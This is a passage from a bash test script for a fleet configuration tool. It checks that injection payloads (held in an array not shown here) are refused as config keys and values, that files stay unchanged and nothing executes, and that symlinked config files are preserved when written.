# Layer 4, the parse and the read-back, alone: a block line that is not what
# was meant (an unquoted value, here forced past the first three) is refused.
CANDIDATE_OK="$(lib 'fleetconf_line() { printf "%s=%s\n" "$1" "$2"; }
  fleetconf_with_lock() { shift; "$@"; }
  sleep_token_of() { :; }; host_job_log() { :; }
  dir='"$LF"'; roster='"$ROSTER"'; fleet=lf; mode=set; dry=1; json=0; ks=(FLEET_HUMAN); vs=("a b"); declare -A req=([FLEET_HUMAN]=1)
  fleetconf_apply' 2>&1)"
t layer-readback-refuses-what-does-not-read-back 1 "$(grep -c 'refused, nothing written: FLEET_HUMAN reads back as' <<<"$CANDIDATE_OK")"
# End to end, every payload as a value of every kind of key, and as a key.
CONF_SUM="$(sum "$CONF")"; ROSTER_SUM="$(sum "$ROSTER")"; JOURNAL_N="$(n <"$JOURNAL")"
i=0
for P in "${PAYLOADS[@]}"; do
  i=$((i + 1))
  for k in FLEET_HUMAN FLEET_ALERT_DEST FLEET_ALERT_NOTIFIER FLEET_MAX_RUNNING sleep.alpha; do
    capture config set lf "$k=$P"
    t "injection-refused[$i:$k]" 2 "$RC"
  done
  capture config set lf "$P=1"
  t "injection-as-a-key-refused[$i]" 2 "$RC"
done
t injection-fleet-conf-untouched "$CONF_SUM" "$(sum "$CONF")"
t injection-roster-untouched "$ROSTER_SUM" "$(sum "$ROSTER")"
t injection-nothing-journalled "$JOURNAL_N" "$(n <"$JOURNAL")"
bash -c 'source "$1" >/dev/null 2>&1' _ "$CONF"
t injection-nothing-ran 0 "$([ -e "$PWN" ] && echo 1 || echo 0)"

# --- a symlinked fleet.conf stays a link ----------------------------------------------------
mv "$FLEETS/dev/fleet.conf" "$TMP/dev-fleet.conf"
ln -s "$TMP/dev-fleet.conf" "$FLEETS/dev/fleet.conf"
capture config set dev FLEET_MAX_RUNNING=3
t symlink-set-exits-0 0 "$RC"
t symlink-stays-a-link 1 "$([ -L "$FLEETS/dev/fleet.conf" ] && echo 1 || echo 0)"
t symlink-target-written 1 "$(grep -c '^FLEET_MAX_RUNNING=3$' "$TMP/dev-fleet.conf")"
OUT="$(lib 'source "$CREW_ROOT/shared/lib/host/mechsvc.sh"; mechsvc_switch_write "'"$FLEETS/dev"'" svcbox' 2>&1)"
t symlink-the-switch-keeps-the-link "1 1" "$([ -L "$FLEETS/dev/fleet.conf" ] && echo 1 || echo 0) $(grep -c '^MECHANIC_SERVICE_BOX=svcbox$' "$TMP/dev-fleet.conf")"
t another-fleet-untouched 0 "$(grep -c '^FLEET_MAX_RUNNING=3$' "$CONF")"

# --- the floor's /api/config over the same CLI ----------------------------------------------
if out="$(python3 "$ROOT/fleet-floor/test/config.py" 2>&1)"; then r=ok; else r=FAILED; printf '%s\n' "$out" | grep -v '^ok '; fi
t floor-route-suite ok "$r"
t floor-route-suite-ran-its-assertions 1 "$(grep -c '^config: passed [1-9][0-9]*, failed 0$' <<<"$out")"

suite_finish
